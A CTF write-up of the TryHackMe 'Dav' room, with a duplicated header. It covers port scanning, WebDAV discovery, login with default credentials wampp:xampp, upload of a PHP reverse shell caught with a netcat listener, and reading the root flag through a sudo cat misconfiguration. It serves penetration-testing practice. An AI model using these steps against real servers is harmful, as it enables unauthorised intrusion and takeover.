# 🚩 TryHackMe: Dav — CTF Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Easy-9fef00?style=flat-square&labelColor=111111)
![Platform](https://img.shields.io/badge/Platform-TryHackMe-9fef00?style=flat-square&labelColor=111111)
![Type](https://img.shields.io/badge/Category-Boot2Root-9fef00?style=flat-square&labelColor=111111)
![Author](https://img.shields.io/badge/By-abhijeet11yadav-9fef00?style=flat-square&labelColor=111111)
# 🚩 TryHackMe: Dav — CTF Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Easy-9fef00?style=flat-square&labelColor=111111)
![Platform](https://img.shields.io/badge/Platform-TryHackMe-9fef00?style=flat-square&labelColor=111111)
![Type](https://img.shields.io/badge/Category-Boot2Root-9fef00?style=flat-square&labelColor=111111)
![Author](https://img.shields.io/badge/By-abhijeet11yadav-9fef00?style=flat-square&labelColor=111111)

> A boot2root machine for FIT and BSides Guatemala CTF. A great reminder that simple misconfigurations and basic enumeration often beat complex exploits.

---

## 📋 Overview

| Field | Details |
| :--- | :--- |
| **Room** | [Dav (TryHackMe)](https://tryhackme.com/room/bsidesgtthompson) *(replace with Dav room link)* |
| **OS** | Linux |
| **Key Topics** | WebDAV, Default Credentials, File Upload, `cadaver`, `sudo` Misconfiguration |
| **Tools Used** | OpenVPN, Nmap, Gobuster, `cadaver`, Netcat, PHP Reverse Shell |

---

## 🛠️ Step-by-Step Walkthrough

### 1. Connect via OpenVPN
First, connect to the TryHackMe network using your OpenVPN configuration file:

```bash
sudo openvpn <your-profile>.ovpn
```

---

### 2. Nmap Scan
Run a port and service scan against the target machine:

```bash
nmap -sC -sV -oN nmap_scan.txt <TARGET-IP>
```

* **Result:** Only **Port 80 (HTTP)** is open, running an Apache web server.
* Visiting `http://<TARGET-IP>/` in the browser displays the **default Apache2 Ubuntu page**.

---

### 3. Directory Enumeration
Since the main page didn't reveal anything, I ran directory brute-forcing using Gobuster:

```bash
gobuster dir -u http://<TARGET-IP>/ -w /usr/share/wordlists/dirb/common.txt
```

* **Result:** Found an interesting directory: **`/webdav`**.
* Visiting `http://<TARGET-IP>/webdav/` prompts for **user authentication** (Basic Auth login box).

---

### 4. Researching WebDAV
After searching Google for what WebDAV is, I learned that **WebDAV (Web Distributed Authoring and Versioning)** is an HTTP extension that allows users to **upload, download, edit, and manage files** directly on a web server.

---

### 5. Finding Default Credentials
Searching for default WebDAV credentials led to a list of commonly used username/password pairs. One of the default combinations worked:

* **Username:** `wampp`
* **Password:** `xampp`

---

### 6. Connecting with `cadaver`
With valid credentials, I used **`cadaver`** (a command-line WebDAV client) to connect directly to the server from the terminal:

```bash
cadaver http://<TARGET-IP>/webdav/
```

Enter `wampp` as the username and `xampp` as the password when prompted. This gives direct access to upload files to the `/webdav` directory.

---

### 7. Uploading the PHP Reverse Shell
I downloaded the **Pentestmonkey PHP reverse shell** (`shell.php`), updated the `$ip` (to my TryHackMe OpenVPN `tun0` IP) and `$port` (e.g., `1234`), and uploaded it using `cadaver`:

```text
dav:/webdav/> put shell.php
```

---

### 8. Catching the Reverse Shell
Before triggering the shell, I started a Netcat listener on my Kali machine:

```bash
nc -lvnp 1234
```

Then, I visited the uploaded file in the browser:

```text
http://<TARGET-IP>/webdav/shell.php
```

This triggered the payload and granted a reverse shell on the target machine. *(Optional: stabilized the shell using Python PTY: `python3 -c 'import pty; pty.spawn("/bin/bash")'`)*

---

### 9. Capturing the User Flag (`user.txt`)
Navigating through the user's home directory, I located and read the user flag:

```bash
cat /home/<user>/user.txt
```

---

### 10. Privilege Escalation & Root Flag (`root.txt`)
At first, I spent way too much time searching for complex privilege escalation vectors and exploits. When nothing worked, I went back to the basics and ran a simple checklist command:

```bash
sudo -l
```

This revealed that the current user had permission to run **`cat` with `sudo` privileges** (without needing a password).

Using that, I read the root flag directly:

```bash
sudo /bin/cat /root/root.txt
```

🚩 **Box Rooted!**

---

### 11. Conclusion
Solving **Dav** reinforced one of the most important lessons in penetration testing: **never skip the fundamentals.**

* **Don't overthink easy wins:** It's tempting to jump straight into automated scripts and CVEs, but basic checks like `sudo -l` save hours of wasted effort.
* **Research what you find:** Stopping to understand how WebDAV works immediately turned a login prompt into a file-upload vector.
* **Default credentials still matter:** One unchanged `wampp:xampp` credential was all it took to compromise the entire server.

---

*Happy Hacking!* — [Abhijeet Kumar Yadav](https://github.com/abhijeet11yadav) | [TryHackMe](https://tryhackme.com/p/abhijeetrashi46)
